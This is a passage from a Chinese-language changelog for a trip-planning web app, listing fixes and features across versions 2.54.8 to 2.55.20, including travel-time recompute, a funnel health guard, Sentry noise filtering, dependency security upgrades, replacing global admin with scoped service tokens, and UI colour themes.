  - `load-env-script` 測試在 Windows 避免選到 WSL launcher `bash.exe`；改為優先找 Git Bash 並 probe ANSI-C `$'...'` export 行為，保留 macOS production zsh 優先。
  - Vitest 在 Windows cap `maxWorkers=4`，避免 jsdom heavy mount full suite 併發過高造成 timeout；`NewTripPage` smoke 補明確 15s timeout。
  - API integration suite 的 Miniflare D1 改用 per-process in-memory DB id、migration promise 與完成 schema 偵測，並調高 API hook/test timeout；`npm run test:api` full suite 可穩定跑完。

## [2.55.20] - 2026-07-07

### Fixed
- **funnel-guard L3 短暫 blip 容忍 — edge 瞬斷不再誤 heal + 誤警報（型態 D）**（`scripts/funnel-guard/`）
  - 2026-07-07 08:21 incident：Tailscale edge 33 秒瞬斷（L1 本機 serve state 與 L2 authoritative DNS 全程正常，只 L3 direct HTTPS reach 失敗後自癒），舊邏輯單次 L3 fail 立刻 heal → 3 輪無效 `serve reset`（reset 瞬間 funnel 真 off 反而小幅加重）+ heal_failed Telegram 噪音。
  - `is_funnel_healthy` 的 L3 分支改**重試確認**：fail 後間隔 `L3_RETRY_INTERVAL`（預設 15s）重驗，3 次全 fail 才判 unhealthy。瞬斷自癒 → 0 heal 0 噪音；型態 B（持續 TLS stall）→ heal 照舊（偵測延遲 +30s 可接受）。heal 後重驗改單次（`is_funnel_healthy 1`）— 不 double retry 窗，sustained outage 的 heal_failed 警報不被拖過 launchd 120s interval（codex review P1）。
  - `is_funnel_reach_ok` 失敗細節存 `REACH_DETAIL`（ip / curl exit / http_code）進 log — 本次事後只有「reach 失敗」四個字，診斷靠猜。
  - test-guard.sh 補 [6] 型態 D 不變量（blip fail→pass 判 healthy 不 heal、持續 fail 恰 3 次 probe、單次模式恰 1 次）+ vitest 鎖測同步（+4 條）。
  - 純 mac mini 本機 launchd ops script，不影響 CF Pages app（redeploy no-op）。

## [2.55.19] - 2026-07-06

### Fixed
- **車程重算補齊 — 刪除/搬日/複製後車程自動更新，任何來源的缺口 self-healing**（user 回報：刪除景點沒重算、移動沒重算、新增有時候也沒有）
  - 重盤發現：車程 invalidation 散彈式分佈在各頁「自己記得打」`/recompute-travel` — 新增/換 POI/拖曳排序有打；**刪除（TimelineRail + EditEntryPage）、搬日/複製（EntryActionPage）、後端直寫（AI chat / import / share clone / tp-\* CLI）全漏**。刪除後 FK cascade 移除舊 pair，新相鄰 pair 缺 row 沒人算，TravelPill 連 ⚠ 手動重算鈕都不 render，user 無從補救。
  - **兩層修法**：(1) **self-healing** — TimelineRail render 偵測「相鄰 pair 缺 segment 或 `computed_at=NULL`」→ 自動 day-scoped recompute，任何來源（含後端直寫）的缺口都補得到；(2) **顯式觸發** — 刪除 ×2、move（來源+目標日）、copy（目標日）補打，即時不等 render。
  - 防護集中在新 `src/lib/travelRecompute.ts` single-flight helper（全部 11 個觸發點統一走它）：同 scope 併發共用 promise、auto 以 **gap-signature 防重**（同缺口只試一次、缺口變化天然 re-arm，unhealable 缺座標 pair 不被無關 mutation 反覆白燒）、缺座標 pair 不觸發（backend 也算不出）、drag optimistic order 未 commit 前不誤判、唯讀 viewer 403 → 該 trip auto 全停、`ready` gate 防首次載入空 map 誤判、auto 的 day 解析失敗 skip 不放大成全 trip（47-pair 貼 CF 50 subrequest 上限）。
  - **缺 row pair 補 ⚠ affordance**：TravelPill 新增 missing 狀態復用既有「車程未更新」stale chip — 手動重算永遠有入口。拖曳排序的顯式 recompute 同時 day-scope 化（原全 trip，5 天 trip 燒 5x Google quota）。
  - 雷（review 抓到已修）：EntryActionPage `days` state nullable → `dayNumFromId` 簽名放寬（本地 tsc 被 TS5101 config error 短路成假綠，CI 才會紅）；`useTripSegments.ready` 只在 fetch 成功 set（transient read 失敗不引發 write-side recompute）。
  - +30 unit tests（helper single-flight/signature/403 語意、TimelineRail self-healing、hook ready、EntryActionPage move/copy scope），全量 3432 綠。future direction 記於 PR：後端 mutation 層 mark-stale（setMaster 模式推廣到 delete/move/copy + 佔位 row）可再下沉一層。

## [2.55.18] - 2026-07-06

### Fixed
- **load-env.mjs 改用 `dotenv.parse()` 根治 stdout 污染**（`scripts/lib/load-env.mjs`，scheduler env loader）
  - dotenv v17 的 `config()` 會把「injected env … `{ override: true }`」提示印到 **stdout**（v16 無此行為）。本 loader 契約是「stdout 只有 `export KEY=$'…'` 行、供 scheduler-common 用 `eval` 注入 env」，被那行提示污染後 `eval` 進 zsh 觸發 `parse error near '}'`，整個 env 載入失敗。本地 `node_modules` drift 到 dotenv 17（upgrade branch 的 `npm install` 遺留），CI 用 `npm ci` 照 lock 裝 v16 不受影響 → 本地 7/9 test 紅、CI 綠。
  - 改用 `dotenv.parse(fs.readFileSync(path))`（純函數）取代 `config()`：不注入 `process.env`、不碰 stdout、與 dotenv 版本無關。同時移除死碼 `result.error` 分支（`config` 的 error 只在檔案 IO 失敗觸發，已被前面 `existsSync` 擋；殘餘 EACCES 由 `readFileSync` throw 承接，exit≠0 行為等價）。
  - 安全面 net-positive：移除 stdout tip（原本洩漏 env 檔路徑）+ 不再注入 `process.env`（secrets 不會意外進 child process env）。9 個 load-env unit test 從 7-fail 轉全綠，全量 3399 test 綠。
  - 純 mac mini 本機 scheduler ops loader，不影響 CF Pages app（VERSION bump 觸發的 redeploy 為 no-op）。

## [2.55.17] - 2026-07-05

### Fixed
- **funnel-guard 健康判定改用 authoritative DNS，根治 recursive resolver 誤報 flapping**（`scripts/funnel-guard/`）
  - 2026-07-05 incident：funnel-guard（mac mini launchd，每 120s）原本用 recursive resolver（1.1.1.1/8.8.8.8）驗證 funnel `:443` 是否對外可達。但大型 recursive 對 `*.ts.net` funnel hostname 反覆 NXDOMAIN — Tailscale 週期性 re-publish record 造成極短消失 window → resolver negative-cache 300s（Cloudflare/Google 尤甚，Quad9 較穩）。這不代表 funnel drift，卻觸發 heal 的 `serve reset`，reset 瞬間 funnel 真的 off → 再製造 negative-cache → self-perpetuating flapping + Telegram 噪音。funnel 服務本身（本機 serve state + authoritative DNS + ingress HTTPS/TLS）全程健康。
  - L2/L3 健康判定改查 **authoritative NS（dnsimple）的 A record + 用該 IP direct HTTPS reach**，不再依賴 recursive resolver。真 drift（控制平面沒發布 → authoritative 也 NXDOMAIN）仍偵測得到 → heal；假 drift（authoritative 有、只是 recursive cache）→ 判 healthy 不 heal。NS delegation 走系統 resolver 可接受（NS record 穩定少變，不像 funnel A record 頻繁 re-publish）。
  - 順修 codex adversarial 抓到的**既有 L3 bug**：`curl` transport fail（TCP refused / TLS / timeout）時 `%{http_code}=000`，被 `^[0-9]{3}$` 誤判 reachable → dead ingress 判 healthy 不 heal。改 `^[1-5][0-9]{2}$` 排除 000。
  - 新增 `scripts/funnel-guard/test-guard.sh` 本機 self-check（syntax + authoritative resolve + 真 drift 偵測 + 000 false-healthy 防護）+ `guard.sh` 加 `GUARD_SOURCE_ONLY` 測試 hook + README 三層健康檢查/偵錯同步。
  - 純 mac mini 本機 launchd ops script，不影響 CF Pages app（VERSION bump 觸發的 redeploy 為 no-op）。

## [2.55.15] - 2026-06-29

### Fixed
- **daily-check 不再把 `/api/route` 預期 502 當 critical 噪音**（daily-check Phase B）
  - `/api/route` 回 `MAPS_UPSTREAM_FAILED: Routes empty result` 是 Google Routes API 回報兩點間**無可行駛路線**（如沖繩跨海跳島），依 P11/T13 刻意 → 502（無 Haversine fallback）。前端 `useRoute` 對 502 已優雅降級（隱藏 polyline，無全頁錯誤），Sentry 0 users。屬預期地理狀況非 code bug，卻每天觸發 daily-check critical alert。
  - 在 `scripts/daily-check.js` 的 `queryApiErrors` 加入精確過濾（`status = 502 AND path = '/api/route' AND error = 'MAPS_UPSTREAM_FAILED: Routes empty result'`），與既有 401/403/429、docs 404、anonymous 405 過濾一致。**只比對此 error 字串** — 真正 upstream 故障（timeout/5xx/parse，error 字串不同）仍照常上報 critical。
  - `daily-check-api-errors.test.ts` 加 source-grep 鎖測，防 filter 被誤刪。

## [2.55.14] - 2026-06-28

### Added
- **每日行程時間軸顯示「離開時間」**（user 需求）
  - 互動式 timeline（`TimelineRail`）每個景點 sub-line 原本只顯示**抵達時間**（例「09:00 · 景點 · 4 hr」）。離開時間（`endTime`）資料早存於 `trip_entries.end_time`、EditEntryPage 可編、且已用來算停留時數，只是 timeline 沒把絕對值顯示出來。現改顯示**抵達–離開區間**（例「09:00–13:00 · 景點 · 4 hr · ★4.6」，格式 B：區間 + 停留時數並存）。
  - 新增 `timelineUtils.formatTimeRange(start, end)`：en-dash「–」分隔，只有抵達 → 單一時間，只有離開（罕見）→ 離開時間，皆空 → ""。
  - 列印行程表（`mapDay` composedTime）早已是 `start-end` 合成，本次只改互動 timeline。
  - SoT 同步：mockup `tp-stop-v-time` 加區間（grid time col 60→88px 容納）+ DESIGN.md 新增「時間軸時間顯示」規範。
  - 驗證：56 timelineUtils tests（含 4 新 formatTimeRange case）+ 3396 unit + tsc + lint 全綠。

## [2.55.13] - 2026-06-28

### Fixed
- **Google Places 台灣地址簡體 → 繁體**（/tp-rebuild enrich 觸發，trip-3rlt 小琉球）
  - Google Places API v1 對部分台灣 POI 的 address（`formattedAddress` 與 `addressComponents` 兩者）回**簡體中文**（如「929台灣屏东县琉球乡」），實測 `languageCode=zh-TW` / `zh-Hant-TW` / `regionCode=TW` 皆無法改變（Google 端地址資料 locale，非請求參數問題）；`displayName`（店名）不受影響。enrich 會反覆把 `pois.address` 覆寫成簡體。
  - 新增 `src/lib/maps/zh-tw-address.ts`：台灣地址簡轉繁（`S2T_TW` 僅收**無破音歧義字**，排除 后/松/台/叶/庄/机/宁/万 等一簡對多繁），接在共同出口 `normalizePoiAddress` → poi-search（`searchPlaces`）+ `getPlaceDetails` + enrich 一併修正。
  - 台灣判定 **anchor 到 country 前綴位置**（`/^\s*(\d{3}|\d{5,6})?\s*(台灣|臺灣|台湾)/`，限台灣郵遞區號長度），不用 substring — 避免含「台灣」當地名的他國地址（如日本「東京都新宿区台灣広場」）被誤轉其中的簡日共用字「区→區」（silent corruption，且 _poi / backfill 寫入路徑可達）。
  - 既有 `scripts/backfill-poi-addresses.ts` 因共同出口自動涵蓋簡轉繁 backfill；prod 現無簡體台灣 POI（dry-run 0 row）。
  - 驗證：3386 unit tests（含 5 新簡轉繁 / 日本保護 / 破音 / anchor case）+ `tsc --noEmit` 全綠。adversarial + Codex cross-model review 抓到並修正 anchor substring corruption 與破音字 invariant 違反。

## [2.55.12] - 2026-06-28

### Added
- **移動段不存在時可手動設移動方式**（user 截圖需求）
  - EditEntryPage 編輯景點頁的「移動」區塊，當 segment 尚未建立（recompute travel 未跑）時，原本只顯示「尚未有移動段資料」placeholder、無法編輯。現改為直接顯示可編輯的 segmented control（開車 / 步行 / 大眾運輸），user 選擇即建立 segment，不必等 recompute。
  - 新增 `POST /api/trips/:id/segments`：by-(from_entry, to_entry) upsert 建立 segment（trip_segments `UNIQUE(from_entry_id, to_entry_id)` → INSERT ON CONFLICT）。driving/walking 打 Google Routes 算 min/distance（source=google），transit 手填分鐘（source=manual）；缺座標/API 失敗 → stale（min=NULL）。含 requireAuth + hasWritePermission + IDOR 檢查（兩 entry 須屬該 trip）。
  - 抽 `functions/api/trips/[id]/segments/_shared.ts`（`resolveSegmentTravel`）：PATCH /:sid 與 POST 共用「算 travel」邏輯（DRY）。並補 `assertGoogleAvailable` kill-switch guard，對齊 recompute-travel（MAPS_LOCKED quota lock 時不燒 Google Routes，順修 PATCH pre-existing bypass）。
  - 驗證：unit + API tests 全綠（segments POST 13 case：driving/transit/upsert/stale/IDOR/401/403/min 邊界；EditEntryPage 4 case：no-segment 顯示 control / 選開車建立 / 選大眾運輸建立 / 不重複 POST）。adversarial + Codex cross-model review SHIP。

## [2.55.11] - 2026-06-28

### Fixed
- **Sentry 噪音過濾：Service Worker 註冊 AbortError「Operation has been aborted」變體**（daily-check 2026-06-28 觸發）
  - v2.55.9 的 `SW_REGISTER_TIMEOUT_RE` 只比對「Timed out while trying to start the Service Worker」，但同一 root cause（auto-injected `register('/sw.js')` reject，0 user functional impact）還有第二個 message 變體「Operation has been aborted」（Sentry issue `7578437046`）未被涵蓋，仍上報為 unhandledrejection。
  - 改為 `SW_REGISTER_NOISE_RE`：要求 `Failed to register a ServiceWorker` 前綴 + 兩個已知 reject 訊息之一，兩變體一起 drop。前綴比對避免誤殺其他 `AbortError`（如 fetch abort 也叫「Operation has been aborted」）。
  - 驗證：3376 unit tests（含 2 新 noise-filter case：drop 新變體 + keep 無 SW 前綴的 generic abort）+ `tsc --noEmit` 全綠。

## [2.55.9] - 2026-06-27

### Fixed
- **Sentry 噪音過濾：Service Worker 註冊 timeout**（daily-check 2026-06-27 觸發）
  - 慢速裝置上瀏覽器 `register('/sw.js')`（vite-plugin-pwa autoUpdate 自動注入）會 reject `AbortError: Timed out while trying to start the Service Worker`，冒泡成 unhandledrejection 進 Sentry（93 次 / 0 user functional impact）。
  - SW 是純 enhancement（`navigateFallback: null`，只做 precache + runtime cache），啟動 timeout 對 user 零功能影響；`main.tsx` 早已對 `getRegistration`/`update` reject 靜默吞，但此 timeout 來自 auto-injected `register()` 無 catch 點。
  - `isNoiseEvent` 新增 `SW_REGISTER_TIMEOUT_RE` matcher，在 `beforeSend` drop 此事件；只比對啟動 timeout 字串，真實 SW precache 錯誤仍上報。
  - 驗證：3374 unit tests（含 2 新 noise-filter case）+ `tsc --noEmit` 全綠。

## [2.55.8] - 2026-06-19

### Security
- **npm audit 修復 → 0 vulnerabilities**（daily-check 2026-06-19 觸發）
  - **`nodemailer` `^8.0.10` → `^9.0.1`**（high）：修 message-level `raw` option 繞過 `disableFileAccess`/`disableUrlAccess` 導致任意檔案讀取 + full-response SSRF（GHSA-p6gq-j5cr-w38f）。本專案 mailer 僅傳標準 `to/from/subject/text/html`，未用 `raw`，實際無暴露；升級消除告警並對齊上游修補。`createTransport` SMTP 用法 9.x 完全相容。
  - **transitive 修補**（`npm audit fix`）：`dompurify`(moderate)、`esbuild`/`vite`/`undici`/`ws`/`shell-quote`(build/dev tooling，不進 Cloudflare Pages runtime)。
  - 驗證：3372 unit tests + `tsc --noEmit` + prod build 全綠。

## [2.55.7] - 2026-06-16

### Changed
- **移除全域 admin → Phase 3：清除 admin 殘留 + per-trip `role='admin'` migration** — 收掉 Phase 1 的向後相容雙接受，全域 admin 概念從 code + schema 徹底消失。授權純 owner/permissions（user）+ service-token ops/companion scope（維運）。
  - **`AuthData.isAdmin` 移除（57 檔）**：`src/types/api.ts` 去 `isAdmin` 欄位、`functions/api/_types.ts` 去 `Env.ADMIN_EMAIL`、`_middleware.ts` 三處 auth 物件不再帶 `isAdmin`。35 個 consumer handler 的 `hasPermission`/`hasWritePermission`/`requirePoiWrite` 第 4 個 `auth.isAdmin` 參數一併移除（gate 全部保留，純收緊）。
  - **`hasOpsScope` 去雙接受**：移除 `|| scopes.includes('admin')` — 只帶舊 `admin` scope 的 token 不再被當維運身份（須重 provision 細粒度 ops scope）。`requireAdmin` 刪除。
  - **`PATCH /api/requests/:id`（Claude CLI 回覆 chat + 健檢/筆記完成 hook）** → `requireScope(context, 'companion')`（原 admin-only）。companion 是 tp-request scheduler 的既有身份；純維運 token（如僅 `ops:maps`）不再能誤觸發 chat 回覆路徑。
  - **migration 0080**：`trip_permissions.role` CHECK 去 `'admin'`（→ owner/member/viewer）。⚠️ prod 實測有 4 個 `role='admin'` row（歷史遺留），migration 先 `UPDATE admin→member`（保留讀寫權限，最接近語意）再 swap 收緊 CHECK。無 children FK，標準 swap。附 rollback。
  - **前端對齊**：`CollabRole` type 去 `'admin'`、`CollabPanel` 移除 `ROLE_BADGE_INFO.admin` + `isOwnerLike` 的 admin 分支；`permissions.ts` POST 不再接受 `role:'admin'`（migration 後該值會違反 CHECK）。
  - **刪 `functions/api/admin/test-alert.ts`**（admin-only forensic endpoint，隨全域 admin 移除）。
  - **部署順序（強制）**：先 apply migration 0080 再 merge PR — 前端已移除 `ROLE_BADGE_INFO.admin`，若殘留 admin row 會 crash；migration-first 保證新前端只見遷移後資料。見 `docs/plans/2026-06-phase3-runbook.md`。
  - 品質 gate：`/simplify`（4 agent）+ `/cso --diff`（security-auditor 逐點驗 OWASP A01 無回歸）+ `/review`（enum-completeness 抓出前端 `CollabRole` 半遷移 + `permissions.ts` migration-後 500）+ 對抗式 chaos 審查（migration failure mode）。tsc clean、unit 3372、api 983 全綠。

## [2.55.6] - 2026-06-16

### Changed
- **移除全域 admin → Phase 2：service token 切 ops scope + cron 維運修復（`scripts/`，不經 CF deploy）** — 配合 Phase 1（v2.55.5）的 ops scope gate，mac mini cron 的 service token 從籠統 `admin` scope 切細粒度 ops scope。
  - **F2（security-auditor outside voice 標的 P1）**：`provision-admin-cli-client.js` `--rotate-secret` cascade-revoke 原打 `oauth_access_tokens`/`oauth_refresh_tokens`（**兩表不存在** → `execD1` 永遠 throw → catch 吞成 warning → 撤銷 silent no-op，舊 token 活到 1h expiry，rotate 動機若是 secret 外洩這 1h 就是攻擊窗口）。改打實際表 `oauth_models`（`name IN ('AccessToken','RefreshToken') AND json_extract(payload,'$.client_id')`，payload client key snake 確認自 `oauth/token.ts:101`）+ 移到 `client_apps` DELETE 之前 + hard-fail（撤銷失敗 abort，不留「client 沒了又沒新 secret」壞狀態）。
  - **provision allowedScopes**：`["admin","trips:read","trips:write","companion"]` → `["ops:maps","ops:poi","ops:cache","ops:trips:read","companion"]`。
  - **cron scope**：`get-tripline-token.js` / `cron-shared.ts` 移除硬寫 `'admin'` default → 不傳 scope，token endpoint 回 client allowed_scopes（`token.ts:239` finalScopes），rotate 前後**自動適配**（rotate 前 admin、rotate 後 ops，無需 code/rotate 同步）。
  - **cron PATH 修（順手，既有 infra bug）**：`tripline-api-server.ts` 的 `auth-cleanup`（裸 `'node'`）+ `google-poi-refresh`（寫死 `/Users/ray/.bun/bin/bun` 已不存在，bun 移到 homebrew）spawn ENOENT 13+ 天沒在跑（stderr 2026-06-14/15）→ 加 `resolveBin` 偵測絕對路徑。
  - rotate 運維（重發 token + 更新 `.env.local` secret + 重啟 launchd + 驗證）見 `docs/plans/2026-06-phase2-runbook.md`。

## [2.55.5] - 2026-06-16

### Changed
- **移除全域 admin → 細粒度 ops scope（Phase 1，向後相容雙接受）** — 人類 session 不再憑 `ADMIN_EMAIL` 取得跨所有 trip 的 admin；改為 owner/permissions + service-token ops scope 授權。`_middleware.ts` 三處 user-session `isAdmin` 一律 `false`；新增 `requireScope`/`hasOpsScope`（`_auth.ts`）：只有 service token（client_credentials）帶對應 ops scope 才放行，user-session 不帶 `scopes` 無法偽造維運權限。
  - 9 個 `/api/admin/*` 維運 endpoint `requireAdmin` → `requireScope('ops:maps'|'ops:poi'|'ops:cache')`。
  - **master POI 寫入**（`PATCH`/`DELETE /api/pois/:id`、`POST /api/pois/:id/enrich`）→ `requirePoiWrite`（F1：cron poi-refresh/backfill 原靠 admin bypass 寫跨-trip master POI，ops scope 設計一度漏列 → 改 service-token `ops:poi`，否則 user 走 owner + tripId 連結檢查）。
  - `GET /api/trips?all=1`、`/api/requests` 跨-trip 讀 → `ops:trips:read`。
  - **audit / rollback**（`/api/trips/:id/audit`、`.../audit/:aid/rollback`）原 admin-only → owner gate（`requireTripWrite`，owner/member 可看/還原自己 trip）。
  - Phase 1 雙接受：`hasOpsScope` 暫時通配舊 `admin` scope，讓尚未 rotate 的 mac mini cron token 不中斷；Phase 2 rotate token + cron scripts 切 ops scope，Phase 3 移除雙接受 + `AuthData.isAdmin`（40 檔）+ `ADMIN_EMAIL` + per-trip `role='admin'` migration。
  - TDD：新增 `ops-scope-gate`（13）+ 對齊 `pois`/`poi-enrich`/`audit`/`rollback`/`admin-endpoints-guard`/`quota-estimate` 既有測試。plan：`docs/plans/2026-06-remove-global-admin.md`（過 /plan-eng-review + security-auditor outside voice，2 P1 已折入）。

## [2.55.4] - 2026-06-16

### Security
- **dompurify low-sev audit 修補（`overrides`）** — `npm audit` 回報 dompurify ≤3.4.8 兩個 low advisory：Trusted Types policy 在 `clearConfig()` 後殘留污染後續 `RETURN_TRUSTED_TYPE`（GHSA-vxr8-fq34-vvx9）、`SAFE_FOR_TEMPLATES` bypass 讓 template 運算式在 `<template>` 內存活（GHSA-gvmj-g25r-r7wr）。dompurify 為 transitive dep（`html2pdf.js`→`jspdf`，PDF 匯出用），實際解析版本 3.4.7。
  - `package.json` overrides 釘 `dompurify: ^3.4.10`（上游 `^3.3.1` range 相容），解析升至 3.4.10 → `npm audit --omit=dev` 歸零。由每日健康檢查 `/tp-daily-check` 自動修復產出。

## [2.55.3] - 2026-06-11

### Fixed
- **stale chunk 自癒涵蓋全部 lazy import（`lazyWithRetry`）** — Sentry「Failed to fetch dynamically imported module: `TripSheet`」。`lazyWithRetry`（deploy 後舊 chunk hash 失效時 retry + reload 自癒）原本只是 `main.tsx` 的 module-local function，route-level pages 都有保護，但 6 個 component 層裸 `lazy()`（`TripPage`→`TripSheet`、`TripSheet`→`TripMapRail`/`ChatPage`、`TripMapRail`/`MapPage`/`GlobalMapPage`→`TpMap`）沒有 fallback → 新 deploy 後舊 client 引用的舊 hash chunk 已不存在 → uncaught error 進 Sentry。
  - 抽 `main.tsx` 的 `lazyWithRetry` 成共用 util `src/lib/lazyWithRetry.ts`，全部裸 `lazy` 改用之。邏輯不變（retry once → reload → reject），`sessionStorage` flag 由 `main.tsx` 既有清除邏輯沿用，不會無限 reload。
  - `tests/unit/trip-map-rail-lazy.test.ts` source-pattern 斷言對齊 `lazyWithRetry`（由每日健康檢查 `/tp-daily-check` 自動修復產出）。

## [2.55.2] - 2026-06-09

### Fixed
- **行程卡 ⋮ 選單被遮（`TripsListPage`）** — `EmbeddedActionMenu` 固定 `r.bottom + 6` 往下展開，靠列表底部的卡片選單超出 viewport 底部、被 `GlobalBottomNav` + Safari 工具列蓋住（選單雖 `z-index: 9000` 在 nav 上層，但超出可視區的部分在螢幕外）。`recompute` 加 **dropUp**：下方放不下（`below + menuH > vh - BOTTOM_SAFE_AREA`）且上方夠 → 改往 trigger 上方展開。`position: fixed` → `r.top` viewport 座標一致。
- **複製行程 title 加「-複製」（`share/[token]/clone.ts`）** — share clone 複製出的行程 `name`/`title` 原樣帶來源、與來源同名難分辨。改 `name` 後綴「-複製」、`title` 有值後綴「-複製」（空則 `null`）→ 顯示標題（`title || name`）一定帶「-複製」。

## [2.55.1] - 2026-06-09

### Fixed
- **`useAutosave` in-flight 競態 — 不再遺失最後一次編輯**（reservation PR Codex follow-up）。`performSave` 在 save 進行中（`inFlightRef`）直接 return，但 save 完成後沒 reschedule 那批被 return 的 pending → 慢請求下「save 期間 user 又 patch」的最後編輯 silently 遺失（除非 onBlur flush 兜底）。影響全站 autosave（per-POI note / reservation 等）。
  - 修：`performSave` finally 後，若 **save 成功** + pending 非空 + online + 無 active timer + **未 unmount** → 排下一輪 save（`performSaveRef` 解遞迴）。`saveSucceeded` flag 確保 error 路徑不自動重排（否則失敗的 save 無限重試）；`isMountedRef` 防卸載後 reschedule（Codex #2）。
  - TDD：`use-autosave-inflight-race`（4）— in-flight 接著存第二批用新 version / 無 pending 不重排 / error 不重排 / unmount 不重排。
  - Known follow-up：`STALE_ENTRY` 409 retry 路徑 in-flight 期間的 patch 仍可能被清空丟失（pre-existing、極罕見，完美修需重構 retry 多-await snapshot）。

## [2.55.0] - 2026-06-09

### Fixed
- **`trip_entry_pois.reservation` 欄位 JSON 污染根治** — reservation 型別是 `string`（文字註解），但 AI 生成路徑曾把結構化訂位狀態寫成 JSON（`{"available","method","url"/"phone","recommended"}`）塞進此欄，prod 43 筆污染、前端（`TimelineRail` / `EditEntryPage`）直接印 → 露出 raw `{...}`。
  - **A 資料清理**（`scripts/normalize-reservation-json.ts`）：每筆 JSON 用 `reservationJsonToText` 萃取人話（`available:no`→「不需訂位」、`yes+website+url`→「建議網路預約：<url>」、`yes+phone`→「建議電話預約：<phone>」）**append 進該 POI 的 `note` 備註**（保留原 note），reservation 清空。url/phone 只在 JSON 內（`reservation_url` 欄位全空），救進 note 不遺失。**deploy 後執行**。
  - **D 寫入防堵**：`days/[num].ts`（AI 生成）+ `trip-pois.ts`（加備選）+ `_import.ts`（匯入 attacker-controlled JSON）三路徑 reservation 寫入套 `normalizeReservation`，防再污染。

### Added
- **reservation per-POI 可編輯（`EditEntryPage`）** — 泛化 `PerPoiNoteRow` 支援 `field='reservation'`（複用 inline edit + autosave PATCH）；alternate 卡 reservation 從唯讀 chip 改成可點擊編輯 row（空值「+ 加訂位資訊」），訂位連結移到 row 右側外連 link（`escUrl` + `rel="noopener noreferrer"` 守護不變）。後端 `PATCH /trips/:id/entries/:eid/pois/:poiId` 加收 `reservation`（validate + JSON-shaped 正規化）。
  - helper `functions/api/_reservation.ts`：`reservationJsonToText`（只認已知 `available:'yes'|'no'` shape，未知 JSON → null 防誤轉資料損毀）+ `normalizeReservation` + `isJsonShapedReservation`。TDD：`reservation-format`（含未知 shape）+ `reservation-write-guard` source-grep contract。Codex adversarial 1-3 修（helper 嚴格化 / import 防堵 / trip-pois 型別驗證）；#4 useAutosave in-flight 競態 = pre-existing（note 同 path、onBlur flush 兜底）→ follow-up。

## [2.54.11] - 2026-06-08

### Changed
- **探索卡 cover 改依 POI 類型三色（`ExplorePage`）** — `/qa` 三色比例稽核發現探索是唯一不符「木棕為主」的頁：cover 用舊的 8 色 hash 裝飾漸層（5/8 是冷色 綠/藍/粉紫/紫/teal、by place_id hash），整頁 POI grid 像彩虹。改成依 POI 類型三色（`poiTypeToTone`）：cover 漸層 = 卡的 `--tone → --tone-deep`（景點/購物=柔褐、住/交通=sage、餐/咖啡=粉、neutral→accent），與行程一覽 cover 一致。探索回歸木棕主（量測：colored 中 sage 89%→brown 98%）。
  - 移除舊 8 色 `.explore-poi-cover[data-tone=1..8]` 規則 + place_id char-sum hash 計算（dead）。收藏/愛心 heart 仍永遠粉、卡身淡底 + 類型標籤 tone 不變。
  - 稽核結論：其餘頁（行程表/一覽/收藏/帳號）皆守住木棕主、sage>粉、綠粉不過重。TDD：`explore-cover-tone.test.ts`（source-grep contract）。

### Fixed
- **探索卡 review follow-ups（`ExplorePage`，Codex adversarial）** — 隨 cover 三色一併修：
  - **a11y（pre-existing）**：收藏 ❤ + 加入行程 ➕ 兩顆互動鈕原本巢在 `aria-hidden="true"` 的裝飾 cover `<div>` 內，整組被移出無障礙樹（螢幕報讀者無法操作）。改為移出成 card 直屬（card 是 `position:relative` 定位脈絡，視覺位置不變），cover 維持 aria-hidden 純裝飾。
  - **對比（cover 三色衍生）**：cover 改三色後，已收藏的粉底 ❤ 疊在 food（粉）cover、柔褐底 ➕ 疊在 attraction（柔褐）cover 上會同色相溶、圓鈕邊界消失。兩顆實心鈕加 neutral 陰影（`box-shadow: 0 1px 4px rgba(0,0,0,.28)`）讓邊界在任何同色系 cover 上恆可辨（不靠淺 tone 當前景）。
  - **測試強化**：cover 漸層 contract 加鎖第二 stop `--tone-deep`；新增行為測試證明 category → tone 綁定（restaurant→粉 / museum→柔褐 / hotel→sage）+ 鎖互動鈕不在 aria-hidden cover 內。

## [2.54.10] - 2026-06-08

### Added
- **帳號依設定分區三色（`AccountPage`）** — 非-POI 頁三色**收齊**（行程一覽/AI聊天之後第 3 站）。設定 hub 每個分區一色，由 `group.tone` 驅動 row icon chip（mockup V1「輕觸」，只 icon chip 上色）：**應用程式=柔褐**（你的偏好）、**共編 & 整合=sage**（連結 app/開發者）、**帳號=pink**（裝置/登出）、**登出=destructive 紅**（保留）。
  - 語意延伸：分區剛好對上三色（協作/整合、系統/安全各有歸屬）；user 拍板 V1 + sage↔pink 對調（共編&整合 sage、帳號 pink）。
  - icon chip = `.tp-account-rows[data-tone]` 帶 `--tone-bg` 底 + `--color-foreground` glyph（~11–12:1，light/dark 皆安全）；tone 規則 `:not(.is-danger)` 排除登出 row，紅 icon 不被蓋。
  - TDD：`account-page.test.tsx` 加 render 斷言（application=accent、collab=sage、account=pink data-tone）。canonical mockup：`docs/design-sessions/2026-06-08-account-tricolor-by-group.html`。

## [2.54.9] - 2026-06-08

### Added
- **AI聊天依角色三色（`ChatPage`）** — 非-POI 頁三色第 2 站。聊天 avatar 依「誰在說話」上 tone（mockup V1「輕觸」，只 avatar 上色、泡泡維持中性）：**你=柔褐**（實心，右側，沿用 base avatar）、**AI 助理=sage**（`.is-ai` → `--color-accent-2-bg`）、**共編旅伴=pink**（`.is-other-user` → `--color-accent-3-bg`）。
  - **修掉現有問題**：原本 AI avatar（foreground 深底）與共編旅伴 avatar（secondary 灰底）意義上撞色、分不出哪句是 AI 哪句是真人；分色後一眼可辨。
  - avatar 用 `--tone-bg` 底 + `--color-foreground` 字（contrast light/dark 皆過 ~7–12:1）；**不用 vivid `--color-accent-2/-3` 實心** —— dark mode 對 foreground 字僅 1.78:1（< WCAG），故用 `-bg` 階。移除不再需要的 `[data-theme=dark]` avatar 覆寫。
  - TDD：`chat-avatar-role-tone.test.ts`（source-grep contract：is-ai=accent-2、is-other-user=accent-3、字=foreground、base=accent）。canonical mockup：`docs/design-sessions/2026-06-08-chat-tricolor-by-role.html`。

## [2.54.8] - 2026-06-07

### Added
- **行程一覽「依目的地三色切換」（`TripsListPage`）** — 三色從 POI 顯示/編輯面延伸到非-POI 頁的第一站。行程卡依目的地上 tone（mockup V3「整卡同色」，user sign-off）：cover 用 tone 漸層 + 卡身 `--tone-subtle` 淡底 + border/hover/選取框/選取點跟 tone。一覽照去的地方分色、同目的地視覺成組（5 個日本柔褐成組、台灣 sage 跳出）。
